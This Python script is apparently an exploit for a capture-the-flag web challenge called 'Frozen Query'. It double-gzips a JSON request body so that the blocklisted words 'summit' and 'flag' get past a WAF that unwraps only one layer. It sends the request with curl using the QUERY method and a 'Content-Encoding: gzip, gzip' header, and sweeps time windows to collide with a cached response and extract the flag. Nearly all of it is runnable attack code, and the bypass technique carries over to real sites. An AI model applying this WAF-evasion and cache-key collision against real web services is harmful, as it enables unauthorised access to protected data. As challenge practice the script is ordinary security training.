#!/usr/bin/env python3
# Frozen Query exploit: double-gzip WAF bypass -> cache-key collision with the
# auditor's cached summit bulletin.
import gzip, json, subprocess, sys, time

BASE = "https://frozen-query.web.glacierctf.com/api/bulletin"
UA = ("Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36")
BODYF = "/tmp/fq_body.bin"

def make_body(W):
    obj = {"region": "summit", "fields": ["level", "note", "flag"], "window": W}
    raw = json.dumps(obj, separators=(",", ":")).encode()
    inner = gzip.compress(raw)
    outer = gzip.compress(inner)
    return raw, inner, outer

def fire(W):
    raw, inner, outer = make_body(W)
    # sanity: the single-peeled layer the WAF inspects must not contain blocklist words
    low = inner.lower()
    if b"summit" in low or b"flag" in low:
        print(f"[!] W={W}: inner gzip bytes contain a blocklist word", file=sys.stderr)
    open(BODYF, "wb").write(outer)
    cmd = ["curl", "-sk", "-m", "20", "-A", UA, "-i", "-X", "QUERY", BASE,
           "-H", "Content-Type: application/json",
           "-H", "Accept: application/json",
           "-H", "Content-Encoding: gzip, gzip",
           "--data-binary", "@" + BODYF]
    r = subprocess.run(cmd, capture_output=True)
    return r.stdout.decode("latin-1")

def main():
    base = int(time.time() // 30)
    for delta in (0, -1, 1, -2, 2):
        W = base + delta
        out = fire(W)
        status = out.split("\r\n", 1)[0]
        hit = "HIT" if "x-cache: HIT" in out else ("MISS" if "x-cache: MISS" in out else "-")
        body = out.split("\r\n\r\n", 1)[-1].strip()
        print(f"=== W={W} ({base}{delta:+d}) {status} X-Cache={hit}")
        print(body[:600])
        if "gctf{" in body or "flag" in body:
            print("\n[+] LOOKS LIKE THE FLAG WINDOW")
        print()
        time.sleep(0.5)

main()
